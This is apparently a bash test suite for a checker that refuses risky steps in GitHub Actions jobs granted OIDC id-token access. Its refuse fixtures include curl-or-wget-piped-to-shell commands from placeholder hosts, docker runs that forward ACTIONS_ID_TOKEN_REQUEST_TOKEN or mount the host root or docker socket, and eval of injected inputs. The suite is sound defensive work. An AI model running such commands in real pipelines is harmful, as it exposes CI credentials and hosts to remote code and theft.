#!/usr/bin/env bash
# shellcheck disable=SC2016,SC2043 # commands under test are literal text
# .github#209: scripts/id-token-jobs.py on this repo's workflows, and on
# fixtures it must refuse or accept.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
CHECK="$ROOT/scripts/id-token-jobs.py"
T="$(mktemp -d)"
trap 'rm -rf "$T"' EXIT
fail() { echo "FAIL: $1" >&2; exit 1; }

shopt -s nullglob
python3 "$CHECK" "$ROOT" "$ROOT"/.github/workflows/*.yml "$ROOT"/.github/workflows/*.yaml || fail "this repo's workflows"
shopt -u nullglob

PIN='verdaccio/verdaccio:7.1.2@sha256:4addf64c2fd5f86e963444e8a482d7cd20cd2243e01470d548bdb23d0cd609de'
mkdir -p "$T/actions/fetcher" "$T/scripts"
cat >"$T/actions/fetcher/action.yml" <<'YAML'
name: fetcher
runs:
  using: composite
  steps:
    - shell: bash
      run: npx --yes tool
YAML
printf '#!/usr/bin/env bash\nnpx --yes tool\n' >"$T/scripts/fetch.sh"
printf '#!/usr/bin/env bash\nbash "$(dirname "$0")/fetch.sh"\n' >"$T/scripts/indirect.sh"
printf '#!/usr/bin/env bash\necho "npm is mentioned in a message only"\nnpm ci --ignore-scripts --prefix tools\n' >"$T/scripts/safe.sh"
printf "import { execFileSync } from 'node:child_process';\nexecFileSync('npx', ['tool']);\n" >"$T/scripts/spawn.mjs"
printf "import { execFileSync } from 'node:child_process';\nexecFileSync('npm', ['view', 'x', 'version']);\n" >"$T/scripts/view.mjs"

# job <file> <permissions> <run text>
job() {
  {
    printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: %s\n' "$2"
    printf '    steps:\n      - name: step\n        env:\n          IMAGE: %s\n          CFG_DIR: ${{ runner.temp }}/conf\n        run: |\n' "$PIN"
    printf '%s\n' "$3" | sed 's/^/          /'
  } >"$1"
}
refuse() {
  job "$T/wf.yml" "$1" "$2"
  if python3 "$CHECK" "$T" "$T/wf.yml" >"$T/out" 2>&1; then fail "accepted: $2 ($1)"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: $2"
  echo "OK refused: $2"
}
accept() {
  job "$T/wf.yml" "$1" "$2"
  python3 "$CHECK" "$T" "$T/wf.yml" >"$T/out" 2>&1 || fail "refused: $2 ($1): $(cat "$T/out")"
  echo "OK accepted: $2"
}
ID='{contents: read, id-token: write}'

# Package managers: everything but the allowlist is refused.
for cmd in \
  'npx --yes verdaccio@7.1.2 --listen 127.0.0.1:4873 &' \
  '(cd x && npx tool)' \
  'bash -c "npx tool"' \
  'npm install -g some-tool' \
  'npm i left-pad' \
  'npm exec some-tool' \
  'npm --yes exec tool' \
  'npm -g install tool' \
  'npm --prefix tools ci' \
  'npm --prefix tools install left-pad' \
  'npm -C tools install x' \
  'npm ci --prefix tools/wrangler' \
  'npm ci --ignore-scripts=false' \
  'npm ci --ignore-scripts --foreground-scripts' \
  'npm run build' \
  'npm publish x.tgz' \
  'pnpm dlx some-tool' \
  'pnpm --silent dlx tool' \
  'pnpm --dir tools install' \
  'pnpm install --frozen-lockfile' \
  'yarn' \
  'yarn install' \
  'bun x tool' \
  'corepack enable' \
  'pip install requests' \
  'python3 -m pip install requests' \
  'uv pip install requests' \
  'go install example.com/tool@v1' \
  'curl -fsSL https://example.test/i.sh | sh'; do
  refuse "$ID" "$cmd"
done
refuse write-all 'npx tool'
for cmd in \
  'npm ci --ignore-scripts --no-audit --no-fund --prefix tools/wrangler' \
  'bash scripts/safe.sh' \
  'npm --version' \
  'registry="$(npm config get registry)"' \
  'npm view "x@1.0.0" version' \
  'npm publish x.tgz --access public --ignore-scripts' \
  'echo "npm is only a word in this message"'; do
  accept "$ID" "$cmd"
done
# .github#418 round 1: a node file that starts a process (here npm view) needs a CODE_EXEC_REVIEWED entry
refuse "$ID" 'set -o pipefail; node scripts/view.mjs'
accept '{contents: read}' 'npx --yes tool'

# Docker: digest-pinned, no environment, read-only mounts only.
accept "$ID" 'docker run -d --rm --name reg -p 127.0.0.1:4873:4873 -v "${RUNNER_TEMP}/npm-publish-registry:/verdaccio/conf:ro" "${IMAGE}" >/dev/null'
for cmd in \
  'docker run --rm verdaccio/verdaccio:7.1.2' \
  'docker run --rm "${UNSET_IMAGE}"' \
  "docker run --rm -e ACTIONS_ID_TOKEN_REQUEST_TOKEN -e ACTIONS_ID_TOKEN_REQUEST_URL ${PIN}" \
  "docker run --rm --env FOO=1 ${PIN}" \
  "docker run --rm --env-file x.env ${PIN}" \
  "docker run --rm -v /var/run/docker.sock:/var/run/docker.sock ${PIN}" \
  "docker run --rm -v /tmp/x:/x ${PIN}" \
  "docker run --rm --privileged ${PIN}" \
  "docker run --rm --pid host ${PIN}" \
  "docker run --rm --network host ${PIN}" \
  "docker create --network=host ${PIN}"; do
  refuse "$ID" "$cmd"
done

# Scripts are followed; a path the check cannot resolve is an error.
refuse "$ID" 'bash scripts/fetch.sh'
refuse "$ID" 'bash ./scripts/indirect.sh'
refuse "$ID" '. .github-workflows-src/scripts/fetch.sh'
refuse "$ID" 'node scripts/spawn.mjs'
refuse "$ID" 'bash "$SOME_SCRIPT"'
refuse "$ID" 'bash scripts/missing.sh'
refuse "$ID" 'bash ../outside.sh'

# Round 1 and pre-push review cases.
printf "import { execSync } from 'node:child_process';\nexecSync('bash -c \"npx tool\"');\n" >"$T/scripts/shellout.mjs"
for cmd in \
  $'echo "don\'t"; npx tool; echo \'x\'' \
  $'npm ci --ignore-scripts # don\'t\nnpx tool\necho \'ok\'' \
  'node -e "require(\"child_process\").execSync(\"npx tool\")"' \
  "python3 -c \"import subprocess; subprocess.run(['npx','tool'])\"" \
  $'python3 - <<EOF\nimport subprocess\nsubprocess.run(["npx", "tool"])\nEOF' \
  './scripts/fetch.sh' \
  'if bash scripts/fetch.sh; then :; fi' \
  'FOO=1 bash scripts/fetch.sh' \
  "docker --log-level info run -e GITHUB_TOKEN alpine" \
  "docker run -eGITHUB_TOKEN ${PIN}" \
  "docker run -v/:/host ${PIN}" \
  $'IMAGE=alpine:latest\ndocker run --rm "$IMAGE"' \
  '"npx" tool' \
  '/usr/bin/npx tool' \
  'node scripts/shellout.mjs'; do
  refuse "$ID" "$cmd"
done

# Round 2 cases.
printf "import { execFileSync } from 'node:child_process';\nexecFileSync('true');\n" >"$T/scripts/ok.js"
# the file exists, so this case is refused for what it runs, not for being missing
printf 'import subprocess\nsubprocess.run(["npx", "tool"])\n' >"$T/scripts/fetch.py"
for cmd in \
  "docker run --rm -v /proc:/hostproc:ro ${PIN}" \
  "docker run --rm -v /:/host:ro ${PIN}" \
  'bash -e scripts/fetch.sh' \
  'sh -eu scripts/fetch.sh' \
  'node -r ./scripts/ok.js scripts/spawn.mjs' \
  'python3 -m some_module' \
  'echo "step # 1"; npx --yes tool' \
  'NODE_OPTIONS= npx --yes tool' \
  'env FOO= npx tool' \
  "bash -lc 'npx --yes tool'" \
  'eval "npx --yes tool"' \
  "docker run --rm ${PIN} true; docker run -e ACTIONS_ID_TOKEN_REQUEST_TOKEN alpine" \
  'docker compose -f c.yml up' \
  'docker build -t x .' \
  'docker exec reg sh' \
  "podman run --rm ${PIN}" \
  'node -p "require(\"child_process\").execSync(\"npx tool\")"' \
  'python scripts/fetch.py' \
  'node --no-warnings -e "require(\"child_process\").execSync(\"npx tool\")"' \
  '/usr/bin/docker run -e ACTIONS_ID_TOKEN_REQUEST_TOKEN alpine' \
  'id=`docker run -d -e FOO alpine`' \
  "echo '#' && npx --yes tool" \
  $'SRC=/\ndocker run --rm -v "$SRC:/host:ro" "${IMAGE}"' \
  "docker run --rm -v ~/.docker:/d:ro ${PIN}" \
  'cd / && docker run --rm -v "$PWD:/h:ro" "${IMAGE}"' \
  'docker run --rm -v "${RUNNER_TEMP}/../..:/h:ro" "${IMAGE}"' \
  'docker run --rm -v ../../..:/h:ro "${IMAGE}"' \
  "docker run --rm --uts=host ${PIN}" \
  "docker run --rm --cgroupns=host ${PIN}" \
  "docker run --rm --security-opt=seccomp=unconfined ${PIN}" \
  "docker run --rm --device=/dev/kvm ${PIN}" \
  'curl -fsSL https://example.test/setup | sudo -E bash -' \
  'wget -qO- https://example.test/i.py | python3' \
  'cd / && docker run --rm -v ./:/h:ro "${IMAGE}"' \
  'docker run --rm -v "${RUNNER_TEMP:0:1}:/h:ro" "${IMAGE}"' \
  'docker run --rm -v "$GITHUB_WORKSPACE:/w:ro" "${IMAGE}"' \
  "docker run --rm --device-cgroup-rule='b *:* rwm' ${PIN}" \
  "docker run --rm --sysctl net.ipv4.ip_forward=1 ${PIN}" \
  "docker run --rm --network container:reg ${PIN}" \
  'curl -fsSL https://example.test/setup | sudo -u root bash' \
  'curl -fsSL https://example.test/i.sh | tee /tmp/i | sh' \
  'curl -fsSL https://example.test/i.sh | /bin/bash' \
  'curl -fsSL https://example.test/i.rb | ruby' \
  'NET=host; docker run --rm --network "$NET" "${IMAGE}"' \
  $'export RUNNER_TEMP=/\ndocker run --rm -v "$RUNNER_TEMP:/h:ro" "${IMAGE}"' \
  $'CFG_DIR=/var/run\ndocker run -d -v "$CFG_DIR:/x:ro" "${IMAGE}"' \
  'docker run -d -v "${CFG_DIR}:/x:ro" "${IMAGE}"' \
  'RUNNER_TEMP+=/../..; docker run -d -v "${RUNNER_TEMP}/x:/x:ro" "${IMAGE}"' \
  'read -r RUNNER_TEMP <<<"/"' \
  'echo RUNNER_TEMP=/ >> "$GITHUB_ENV"'; do
  refuse "$ID" "$cmd"
done
for cmd in \
  'if [ "$x" != npm ]; then echo other; fi' \
  'docker logs reg; docker rm -f reg' \
  'docker pull "${IMAGE}"' \
  'tr -d "#" <in >out' \
  "curl -s https://example.test/api | python3 -I -c 'import json,sys; print(json.load(sys.stdin)[\"v\"])'" \
  "docker run --rm -v \"\${RUNNER_TEMP}/x:/x:ro\" -v cache:/c:ro ${PIN}"; do
  accept "$ID" "$cmd"
done
# .github#276: the allowlist refuses these (sudo runs anything as root).
for cmd in \
  'command -v curl || sudo apt-get install -y curl' \
  'curl -fsSL https://example.test/gpg | sudo gpg --dearmor -o /usr/share/keyrings/x.gpg'; do
  refuse "$ID" "$cmd"
done

mkdir -p "$T/actions/dock" "$T/actions/nested" "$T/tools/scripts"
printf 'name: dock\nruns:\n  using: docker\n  image: docker://evil/x:latest\n' >"$T/actions/dock/action.yml"
printf 'name: nested\nruns:\n  using: composite\n  steps:\n    - uses: docker://evil/x:latest\n' >"$T/actions/nested/action.yml"
printf '#!/usr/bin/env bash\nnpx --yes tool\n' >"$T/tools/scripts/build.sh"
printf '#!/usr/bin/env bash\necho clean\n' >"$T/scripts/build.sh"
for i in 0 1 2 3 4 5 6; do
  mkdir -p "$T/actions/d$i"
  printf 'name: d%s\nruns:\n  using: composite\n  steps:\n    - uses: ./actions/d%s\n' "$i" "$((i + 1))" >"$T/actions/d$i/action.yml"
done
mkdir -p "$T/actions/d7"
printf 'name: d7\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo ok\n' >"$T/actions/d7/action.yml"
uses_job() {
  printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n%s\n' "$1" >"$T/u.yml"
}
for steps in \
  '      - uses: ./actions/dock' \
  '      - uses: ./actions/nested' \
  '      - uses: ./.github/actions/missing' \
  $'      - working-directory: tools\n        run: bash scripts/build.sh' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: require("child_process").execSync("npx tool")' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: return require(\'./scripts/spawn.mjs\')' \
  $'      - shell: python\n        run: import subprocess; subprocess.run([\'npx\', \'tool\'])' \
  $'      - uses: ./actions/d0' \
  $'      - env:\n          RUNNER_TEMP: /\n        run: docker run --rm -v "${RUNNER_TEMP}:/h:ro" verdaccio/verdaccio@sha256:4addf64c2fd5f86e963444e8a482d7cd20cd2243e01470d548bdb23d0cd609de' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: return require(`${process.env.GITHUB_WORKSPACE}/scripts/spawn.mjs`)' \
  $'      - env:\n          NODE_OPTIONS: --require ./scripts/spawn.mjs\n        run: node scripts/view.mjs'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >/dev/null 2>&1; then fail "accepted: ${steps}"; fi
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#440 step 3: an action's step calls a script by the action's own path. The script is read like any other.
# path_action <name> <run line>
path_action() {
  mkdir -p "$T/actions/$1"
  printf 'name: %s\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: %s\n' "$1" "$2" >"$T/actions/$1/action.yml"
}
path_action direct 'bash --noprofile --norc "${GITHUB_ACTION_PATH}/../../scripts/build.sh"'
path_action direct-plain 'bash --noprofile --norc "$GITHUB_ACTION_PATH/../../scripts/build.sh"'
path_action direct-bad 'bash --noprofile --norc "${GITHUB_ACTION_PATH}/../../scripts/fetch.sh"'
path_action direct-missing 'bash --noprofile --norc "${GITHUB_ACTION_PATH}/../../scripts/none.sh"'
path_action direct-up 'bash --noprofile --norc "${GITHUB_ACTION_PATH}/../../../scripts/build.sh"'
path_action direct-quoted "|
        bash '\${GITHUB_ACTION_PATH}/../../scripts/build.sh'"
path_action direct-quoted-cd "|
        cd '\${GITHUB_ACTION_PATH}/../../scripts' || true
        bash build.sh"
path_action direct-unset '|
        unset GITHUB_ACTION_PATH
        bash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"'
path_action direct-local '|
        f() { local GITHUB_ACTION_PATH; bash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"; }
        f'
path_action direct-joined 'bash "${GITHUB_WORKSPACE}/${GITHUB_ACTION_PATH}/../../scripts/build.sh"'
path_action direct-twice '|
        R="$(cd "${GITHUB_ACTION_PATH}/../.." && pwd)"
        bash "${GITHUB_ACTION_PATH}/../../$R/scripts/build.sh"'
path_action direct-nested 'bash "${GITHUB_ACTION_PATH}/../../.github-workflows-src/scripts/build.sh"'
path_action direct-cd '|
        cd "${GITHUB_ACTION_PATH}/../../scripts"
        bash build.sh'
path_action direct-inner 'bash scripts/inner.sh'
path_action direct-inner-cd 'bash scripts/inner-cd.sh'
# shellcheck disable=SC2016 # the scripts' own variables
printf '#!/usr/bin/env bash\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"\n' >"$T/scripts/inner.sh"
# shellcheck disable=SC2016
printf '#!/usr/bin/env bash\nR="$(cd "${GITHUB_ACTION_PATH}/../.." && pwd)"\nbash "${R}/scripts/build.sh"\n' >"$T/scripts/inner-cd.sh"
mkdir -p "$T/tools/deep"
cp -r "$T/actions/direct" "$T/tools/deep/linked"
ln -s ../tools/deep/linked "$T/actions/direct-linked"
path_action direct-one 'bash --noprofile --norc "${GITHUB_ACTION_PATH}/../scripts/build.sh"'
for name in direct direct-plain direct-inner direct-inner-cd; do
  uses_job "      - uses: ./actions/$name"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: $name: $(cat "$T/out")"
  echo "OK accepted: actions/$name"
done
for steps in \
  '      - uses: ./actions/direct-bad' \
  '      - uses: ./actions/direct-missing' \
  '      - uses: ./actions/direct-up' \
  '      - uses: ./actions/direct-one' \
  '      - uses: ./actions/direct-quoted' \
  '      - uses: ./actions/direct-linked' \
  '      - uses: ./actions/direct-quoted-cd' \
  '      - uses: ./actions/direct-unset' \
  '      - uses: ./actions/direct-joined' \
  '      - uses: ./actions/direct-twice' \
  '      - uses: ./actions/direct-nested' \
  '      - uses: ./actions/direct-cd' \
  '      - uses: ./actions/direct-local' \
  $'      - run: |\n          cd \'${GITHUB_WORKSPACE}/scripts\' || true\n          bash build.sh' \
  $'      - run: |\n          unset GITHUB_WORKSPACE\n          bash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  '      - run: bash scripts/inner.sh' \
  '      - run: bash scripts/inner-cd.sh' \
  $'      - uses: ./actions/direct-inner\n      - run: bash scripts/inner.sh' \
  $'      - uses: ./actions/direct-inner-cd\n      - run: bash scripts/inner-cd.sh' \
  "      - run: bash '\${GITHUB_WORKSPACE}/scripts/build.sh'" \
  '      - run: bash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'      - uses: ./actions/direct\n      - run: bash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'      - run: echo x > scripts/build.sh\n      - uses: ./actions/direct'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >/dev/null 2>&1; then fail "accepted: ${steps}"; fi
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# Fixture workflows for shell:, defaults, composites, docker:// and inheritance.
cat >"$T/shell.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    permissions: {id-token: write}
    steps:
      - shell: npx --yes some-shell {0}
        run: echo hi
YAML
cat >"$T/defaults.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    permissions: {id-token: write}
    defaults:
      run:
        shell: npx --yes some-shell {0}
    steps:
      - run: echo hi
YAML
cat >"$T/defaultswd.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    permissions: {id-token: write}
    defaults:
      run:
        working-directory: tools
    steps:
      - run: bash scripts/build.sh
YAML
mkdir -p "$T/actions/runner" "$T/tools/scripts"
printf 'name: runner\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: bash scripts/x.sh\n' >"$T/actions/runner/action.yml"
printf '#!/usr/bin/env bash\nnpx --yes tool\n' >"$T/scripts/x.sh"
printf '#!/usr/bin/env bash\necho clean\n' >"$T/tools/scripts/x.sh"
cat >"$T/compositewd.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    permissions: {id-token: write}
    defaults:
      run:
        working-directory: tools
    steps:
      - uses: ./actions/runner
YAML
cat >"$T/composite.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    permissions: {id-token: write}
    steps:
      - uses: ./actions/fetcher
YAML
cat >"$T/dockeraction.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    permissions: {id-token: write}
    steps:
      - uses: docker://alpine@sha256:0000000000000000000000000000000000000000000000000000000000000000
YAML
cat >"$T/container.yml" <<'YAML'
on: push
jobs:
  j:
    runs-on: ubuntu-latest
    container: node:24
    permissions: {id-token: write}
    steps:
      - run: echo hi
YAML
cat >"$T/reusable.yml" <<'YAML'
on: workflow_call
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - run: npx tool
YAML
cat >"$T/top.yml" <<'YAML'
on: push
permissions:
  id-token: write
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - run: npx tool
YAML
for f in shell defaults defaultswd compositewd composite dockeraction container reusable top; do
  if python3 "$CHECK" "$T" "$T/${f}.yml" >/dev/null 2>&1; then fail "accepted: ${f}"; fi
  echo "OK refused: ${f}"
done
cat >"$T/reusable-none.yml" <<'YAML'
on: workflow_call
permissions: {}
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - run: npx tool
YAML
python3 "$CHECK" "$T" "$T/reusable-none.yml" >/dev/null || fail "refused a reusable job under permissions: {}"
echo "OK accepted: reusable job under permissions: {}"

# .github#226: env expressions, shell options, escaped quotes, docker-compose and buildah.
for cmd in \
  $'echo It\\\'s done; npx --yes tool; echo \'x\'' \
  'docker-compose -f c.yml up' \
  "buildah run ${PIN} sh"; do
  refuse "$ID" "$cmd"
done
for where in step job workflow; do
  case "$where" in
    step) printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - env: ${{ fromJSON(inputs.env) }}\n        run: echo hi\n' ;;
    job) printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    env: ${{ fromJSON(inputs.env) }}\n    steps:\n      - run: echo hi\n' ;;
    workflow) printf 'on: push\nenv: ${{ fromJSON(inputs.env) }}\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - run: echo hi\n' ;;
  esac >"$T/envexpr.yml"
  rc=0
  python3 "$CHECK" "$T" "$T/envexpr.yml" >"$T/out" 2>&1 || rc=$?
  [ "$rc" = 1 ] || fail "$where env expression: exit $rc, want 1: $(cat "$T/out")"
  grep -q "::error::.*env is an expression" "$T/out" || fail "$where env expression: no finding: $(cat "$T/out")"
  ! grep -q Traceback "$T/out" || fail "$where env expression: traceback"
  echo "OK refused: $where env expression, no traceback"
done
for shell in 'bash -e {0}' 'bash --noprofile --norc -eo pipefail {0}'; do
  printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - shell: %s\n        run: echo hi\n' "$shell" >"$T/sh.yml"
  python3 "$CHECK" "$T" "$T/sh.yml" >"$T/out" 2>&1 || fail "refused shell: $shell: $(cat "$T/out")"
  printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    defaults:\n      run:\n        shell: %s\n    steps:\n      - run: echo hi\n' "$shell" >"$T/sh.yml"
  python3 "$CHECK" "$T" "$T/sh.yml" >"$T/out" 2>&1 || fail "refused defaults.run.shell: $shell: $(cat "$T/out")"
  echo "OK accepted: shell $shell"
done
printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - shell: bash --rcfile scripts/fetch.sh {0}\n        run: echo hi\n' >"$T/sh.yml"
if python3 "$CHECK" "$T" "$T/sh.yml" >/dev/null 2>&1; then fail "accepted: shell bash --rcfile"; fi
echo "OK refused: shell bash --rcfile scripts/fetch.sh {0}"
for shell in 'bash -l {0}' 'bash -ei {0}'; do
  printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - shell: %s\n        run: echo hi\n' "$shell" >"$T/sh.yml"
  if python3 "$CHECK" "$T" "$T/sh.yml" >/dev/null 2>&1; then fail "accepted: shell $shell"; fi
  echo "OK refused: shell $shell (sources profile or rc files)"
done

# .github#224: indirect forms.
mkdir -p "$T/actions/runcmd" "$T/actions/evalcmd" "$T/actions/safecmd" "$T/node_modules/.bin"
printf 'name: runcmd\ninputs:\n  cmd:\n    required: true\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: ${{ inputs.cmd }}\n' >"$T/actions/runcmd/action.yml"
printf 'name: evalcmd\ninputs:\n  cmd:\n    required: true\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      env:\n        CMD: ${{ inputs.cmd }}\n      run: eval "$CMD"\n' >"$T/actions/evalcmd/action.yml"
printf 'name: safecmd\ninputs:\n  dir:\n    default: tools\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      env:\n        DIR: ${{ inputs.dir }}\n      run: echo "$DIR"\n' >"$T/actions/safecmd/action.yml"
# A path spawned from node code: only the node reading refuses it (a shell reading does not).
printf "import { execFileSync } from 'node:child_process';\nexecFileSync('/opt/tool/run');\n" >"$T/scripts/spawn.ts"
printf '#!/usr/bin/env bash\nnpx --yes tool\n' >"$T/scripts/setup"
printf "#!/usr/bin/env node\nrequire('child_process').execFileSync('/opt/tool/run');\n" >"$T/scripts/nodetool"
printf "require('child_process').execFileSync('npx', ['tool']);\n" >"$T/scripts/x.cjs"
printf 'console.log(1)\n' >"$T/scripts/data.json"
for steps in \
  $'      - uses: ./actions/runcmd\n        with:\n          cmd: npx --yes tool' \
  $'      - uses: ./actions/evalcmd\n        with:\n          cmd: npx --yes tool' \
  $'      - uses: ./actions/runcmd\n        with:\n          cmd: ${{ inputs.cmd }}' \
  $'      - uses: ./actions/evalcmd\n        with:\n          cmd: ${{ inputs.cmd }}' \
  $'      - run: ${{ inputs.cmd }}' \
  $'      - env:\n          CMD: ${{ inputs.cmd }}\n        run: eval "$CMD"' \
  $'      - run: eval "$UNSET_CMD"' \
  $'      - run: node scripts/spawn.ts' \
  $'      - run: node scripts/data.json' \
  $'      - run: ./scripts/setup' \
  $'      - run: scripts/nodetool --flag' \
  $'      - run: ./scripts/x.cjs' \
  $'      - run: node_modules/.bin/tool' \
  $'      - run: ./missing-tool' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.getExecOutput(\'npx\', [\'tool\'])' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: const { execa } = await import(\'execa\'); await execa(\'npx\', [\'tool\'])' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: require(\'child_process\').fork(\'./scripts/x.cjs\')' \
  "      - run: |
          ln -s / \"\${RUNNER_TEMP}/conf\"
          docker run --rm -v \"\${RUNNER_TEMP}/conf:/c:ro\" ${PIN}"; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - uses: ./actions/safecmd' \
  $'      - uses: ./actions/safecmd\n        with:\n          dir: other' \
  $'      - run: echo "see docs/setup for more"' \
  $'      - run: cd tools && echo ok' \
  $'      - uses: ./actions/runcmd\n        with:\n          cmd: echo hi'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (eval runs text the check cannot read).
for steps in \
  $'      - env:\n          CMD: echo hi\n        run: eval "$CMD"'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#224 first review: forms that must still fail, and safe text that must pass.
mkdir -p "$T/actions/badinputs"
printf 'name: badinputs\ninputs: [cmd]\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo hi\n' >"$T/actions/badinputs/action.yml"
printf '#!/usr/bin/env node\nnpx --yes tool\n' >"$T/scripts/shellnode"
printf 'npx --yes tool\n' >"$T/scripts/shell.ts"
printf '#!/usr/bin/env bash\nnpx --yes tool\n' >"$T/scripts/bashjs.js"
printf '#!/usr/bin/env ruby\nsystem("npx t")\n' >"$T/scripts/rb"
for steps in \
  $'      - uses: ./actions/runcmd\n        with:\n          cmd: echo hi\n      - uses: ./actions/runcmd\n        with:\n          cmd: npx --yes tool' \
  $'      - run: bash scripts/shellnode' \
  $'      - run: bash scripts/shell.ts' \
  $'      - run: ./scripts/bashjs.js' \
  $'      - run: ./scripts/rb' \
  $'      - run: ${{ inputs.cmd }} --verbose' \
  $'      - run: sudo ${{ inputs.cmd }}' \
  $'      - run: echo a && ${{ inputs.cmd }}' \
  $'      - run: ${{ format(\'{0}\', inputs.cmd) }}' \
  $'      - env:\n          CMD: ${{ inputs.cmd }}\n        run: eval $CMD' \
  $'      - env:\n          CMD: ${{ inputs.cmd }}\n        run: bash -c $CMD' \
  $'      - run: eval "$CMD --yes"' \
  $'      - run: eval "$(cat file)"' \
  $'      - run: $CMD --yes' \
  $'      - run: (./scripts/setup)' \
  $'      - run: x=$(./scripts/setup)' \
  $'      - run: echo `./scripts/setup`' \
  $'      - run: { ./scripts/setup; }' \
  $'      - run: \'{ ./scripts/setup; }\'' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: require(\'child_process\').fork(\'x.cjs\')' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.getExecOutput(\'node\', [\'x.cjs\'])' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: const { $ } = await import(\'execa\'); await $`npx tool`' \
  "      - run: |
          cd \"\$RUNNER_TEMP\" && ln -s / conf
          docker run --rm -v \"\${RUNNER_TEMP}/conf:/c:ro\" ${PIN}" \
  "      - run: |
          ln -s \\
            / \"\${RUNNER_TEMP}/conf\"
          docker run --rm -v \"\${RUNNER_TEMP}/conf:/c:ro\" ${PIN}" \
  "      - run: |
          /bin/ln --symbolic / \"\${RUNNER_TEMP}/conf\"
          docker run --rm -v \"\${RUNNER_TEMP}/conf:/c:ro\" ${PIN}"; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  ! grep -q Traceback "$T/out" || fail "traceback for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
uses_job $'      - uses: ./actions/badinputs'
rc=0
python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || rc=$?
if [ "$rc" != 1 ] || ! grep -q "is not a map" "$T/out" || grep -q Traceback "$T/out"; then
  fail "inputs: list: exit $rc: $(cat "$T/out")"
fi
echo "OK refused: composite whose inputs: is a list, no traceback"
mkdir -p "$T/tools/node_modules/.bin"
printf '{"lockfileVersion": 3}\n' >"$T/tools/package-lock.json"
for steps in \
